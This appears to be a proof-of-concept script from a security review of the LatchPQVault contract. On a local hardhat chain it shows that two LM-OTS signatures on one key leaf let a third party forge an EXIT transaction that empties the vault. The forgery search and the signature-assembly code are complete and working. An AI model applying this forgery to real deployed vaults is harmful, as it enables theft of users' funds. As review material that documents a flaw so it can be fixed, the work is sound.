// Review B PoC 3: two honest LM-OTS signatures on one leaf of one key let a third party forge an EXIT that the real
// LatchPQVault accepts. Local hardhat only. Run from /tmp/rvB/pq: node test/reviewB-forge.mjs
import fs from "node:fs";
import { createHash, randomBytes } from "node:crypto";
import { spawn } from "node:child_process";
import { encodeFunctionData, createPublicClient, createWalletClient, createTestClient, http, toHex, keccak256, encodeAbiParameters, parseEther, stringToHex, zeroAddress } from "viem";
import { generatePrivateKey, privateKeyToAccount } from "viem/accounts";
import { hardhat } from "viem/chains";
import * as L from "../js/lms.mjs";

const PORT = 18613, RPC = `http://127.0.0.1:${PORT}`;
const sha = (b) => new Uint8Array(createHash("sha256").update(b).digest());
const A = (n) => JSON.parse(fs.readFileSync(new URL(`../build/${n}.json`, import.meta.url)));
const Vault = A("LatchPQVault"), Factory = A("LatchPQVaultFactory"), Canary = A("LatchCanary"), Mock = A("MockLatch");
const VaultAbi = [...Vault.abi, ...Factory.abi.filter((e) => e.type === "error")];
const chain = { ...hardhat, id: 31337 };
const pub = createPublicClient({ chain, transport: http(RPC) });
const tc = createTestClient({ chain, mode: "hardhat", transport: http(RPC) });
const acct = () => privateKeyToAccount(generatePrivateKey());
const [dep, user, relayer, attacker] = Array.from({ length: 4 }, acct);
const w = (a) => createWalletClient({ account: a, chain, transport: http(RPC) });
const FEES = { maxFeePerGas: 0n, maxPriorityFeePerGas: 0n };
const deploy = async (art, args = []) => (await pub.waitForTransactionReceipt({ hash: await w(dep).deployContract({ abi: art.abi, bytecode: art.bytecode, args, ...FEES }) })).contractAddress;
const read = (address, abi, functionName, args = []) => pub.readContract({ address, abi, functionName, args });

const DOMAIN = stringToHex("LATCH-PQVAULT-v1", { size: 32 });
const ACTION = [{ type: "tuple", components: [{ name: "kind", type: "uint8" }, { name: "payload", type: "bytes" }] }];
const message = (vault, q, deadline, kind, a) => sha(Buffer.from(encodeAbiParameters(
  [{ type: "bytes32" }, { type: "uint256" }, { type: "address" }, { type: "uint32" }, { type: "uint64" }, { type: "uint8" }, { type: "bytes32" }],
  [DOMAIN, 31337n, vault, q, BigInt(deadline), kind, keccak256(encodeAbiParameters(ACTION, [a]))]).slice(2), "hex"));
const enc = (types, vals) => encodeAbiParameters(types.map((t) => ({ type: t })), vals);

const u32 = (x) => Buffer.from([x >>> 24, (x >>> 16) & 255, (x >>> 8) & 255, x & 255]);
function digits(Q) {
  const d = []; for (const b of Q) d.push(b >> 4, b & 15);
  let S = 0; for (const x of d) S += 15 - x;
  const c = (S << 4) & 0xffff; d.push((c >> 12) & 15, (c >> 8) & 15, (c >> 4) & 15);
  return d;
}
const Qof = (I, q, C, m) => createHash("sha256").update(Buffer.concat([I, u32(q), Buffer.from([0x81, 0x81]), C, m])).digest();
// exact probability that a random digest dominates the floor f (64 message digits + 3 checksum digits)
function prob(f) {
  let dist = new Float64Array(961); dist[0] = 1;
  for (let i = 0; i < 64; i++) {
    const nd = new Float64Array(961);
    for (let s = 0; s <= 15 * i; s++) if (dist[s]) for (let c = f[i]; c < 16; c++) nd[s + 15 - c] += dist[s] / 16;
    dist = nd;
  }
  let t = 0;
  for (let s = 0; s <= 960; s++) if (dist[s] && (s >> 8) >= f[64] && ((s >> 4) & 15) >= f[65] && (s & 15) >= f[66]) t += dist[s];
  return t;
}

let node;
try {
  node = spawn("npx", ["hardhat", "node", "--port", String(PORT), "--config", "hardhat.config.cjs"], { cwd: new URL("..", import.meta.url).pathname, stdio: "ignore", detached: true });
  for (let i = 0; i < 120; i++) { try { await pub.getBlockNumber(); break; } catch { await new Promise((r) => setTimeout(r, 500)); } }
  for (const a of [dep, user, relayer, attacker]) await tc.setBalance({ address: a.address, value: parseEther("100") });
  const mock = await deploy(Mock);
  const canary = await deploy(Canary, ["0xC5B547b0e21f7BcB77915Fef731c1EAbA11b7490"]);
  const factory = await deploy(Factory, [canary, mock, mock, mock, mock, mock, mock]);
  const I = randomBytes(16), SEED = randomBytes(32), key = L.keygen(sha, I, SEED);
  const P = { lmsI: toHex(I), lmsRoot: toHex(key.root), owner: zeroAddress, delay: 0, freezeHead: "0x" + "00".repeat(32), startLocked: true, lockOnCanary: false };
  const vault = await read(factory, Factory.abi, "vaultAddress", [P]);
  await pub.waitForTransactionReceipt({ hash: await w(relayer).writeContract({ address: factory, abi: Factory.abi, functionName: "deploy", args: [P], ...FEES }) });
  await pub.waitForTransactionReceipt({ hash: await w(dep).sendTransaction({ to: vault, value: parseEther("25"), ...FEES }) });
  const now = Number((await pub.getBlock()).timestamp);
  const q = 0;

  // honest signature 1 on leaf 0: a send for more than the vault holds. It reverts on chain, so leaf 0 stays unspent,
  // and its bytes are public in the reverted transaction.
  const a1 = { kind: 0, payload: enc(["address", "uint256"], [user.address, parseEther("30")]) };
  const m1 = message(vault, q, now + 3600, 0, a1);
  const sig1 = Buffer.from(L.sign(sha, key, SEED, q, m1, randomBytes(32)));
  try { await w(user).sendTransaction({ to: vault, data: encodeFunctionData({ abi: VaultAbi, functionName: "executePQ", args: [a1, BigInt(now + 3600), q, toHex(sig1)] }), gas: 3_000_000n, ...FEES }); console.log("signature 1 unexpectedly succeeded"); }
  catch (e) { console.log("signature 1 (leaf 0) reverted:", String(e.shortMessage || e.message).slice(0, 80)); }
  console.log("nextLeaf after signature 1:", await read(factory, Factory.abi, "nextLeaf", [keccak256(Buffer.concat([I, Buffer.from(key.root)]))]));

  // honest signature 2 on leaf 0 (a restored device or second journal), handed to a relayer who keeps it.
  // To keep this PoC short we pick, among honest randomizers, one whose pair with signature 1 is cheap to forge;
  // the review report gives the forge cost over random pairs.
  const a2 = { kind: 0, payload: enc(["address", "uint256"], [user.address, parseEther("1")]) };
  const m2 = message(vault, q, now + 3600, 0, a2);
  const d1 = digits(Qof(I, q, sig1.subarray(8, 40), Buffer.from(m1)));
  let best = { p: 0 };
  for (let t = 0; t < 3000000 && best.p < 2 ** -23; t++) {
    if (t % 200000 === 0) console.log("pair search", t, "best 2^" + (best.p ? Math.log2(best.p).toFixed(1) : "-inf"));
    const C = randomBytes(32), d2 = digits(Qof(I, q, C, Buffer.from(m2)));
    const f = d1.map((x, i) => Math.min(x, d2[i]));
    let ub = 1; for (let i = 0; i < 64; i++) ub *= (16 - f[i]) / 16;
    if (ub < Math.max(best.p, 2 ** -26)) continue;
    const p = prob(f);
    if (p > best.p) best = { p, C, f };
  }
  const sig2 = Buffer.from(L.sign(sha, key, SEED, q, m2, best.C));
  console.log(`pair chosen: forge probability per try 2^${Math.log2(best.p).toFixed(1)}`);

  // the attacker: knows only sig1, sig2 and public data. Forges EXIT(attacker) on leaf 0.
  const a3 = { kind: 3, payload: enc(["address", "address[]", "uint256[]"], [attacker.address, [], []]) };
  const dl = now + 7200, m3 = Buffer.from(message(vault, q, dl, 3, a3));
  const f = best.f, ds = [d1, digits(Qof(I, q, best.C, Buffer.from(m2)))], sigs = [sig1, sig2];
  const t0 = Date.now(); let tries = 0, C3, d3;
  for (;;) {
    tries++; C3 = randomBytes(32); d3 = digits(Qof(I, q, C3, m3));
    let ok = true; for (let i = 0; i < 67; i++) if (d3[i] < f[i]) { ok = false; break; }
    if (ok) break;
    if (tries % 4000000 === 0) console.log("forge tries", tries);
  }
  console.log(`forged digest found after ${tries} tries (2^${Math.log2(tries).toFixed(1)}) in ${((Date.now() - t0) / 1000).toFixed(1)} s on one core`);
  const parts = [u32(q), u32(3), C3];
  for (let i = 0; i < 67; i++) {
    const src = ds[0][i] <= ds[1][i] ? 0 : 1, from = ds[src][i];
    let tmp = Buffer.from(sigs[src].subarray(40 + 32 * i, 72 + 32 * i));
    for (let j = from; j < d3[i]; j++) tmp = createHash("sha256").update(Buffer.concat([I, u32(q), Buffer.from([i >> 8, i & 255, j]), tmp])).digest();
    parts.push(tmp);
  }
  parts.push(sig1.subarray(2184));
  const forged = Buffer.concat(parts);
  console.log("forged signature verifies off-chain:", L.verify(sha, I, key.root, m3, forged));
  const before = await pub.getBalance({ address: attacker.address });
  const h3 = await w(attacker).writeContract({ address: vault, abi: VaultAbi, functionName: "executePQ", args: [a3, BigInt(dl), q, toHex(forged)], gas: 3_000_000n, ...FEES });
  const r3 = await pub.waitForTransactionReceipt({ hash: h3 });
  console.log("forged EXIT status:", r3.status, "; attacker gained", Number(await pub.getBalance({ address: attacker.address }) - before) / 1e18, "HYPE; vault left", Number(await pub.getBalance({ address: vault })) / 1e18);
} finally { try { process.kill(-node.pid); } catch {} }
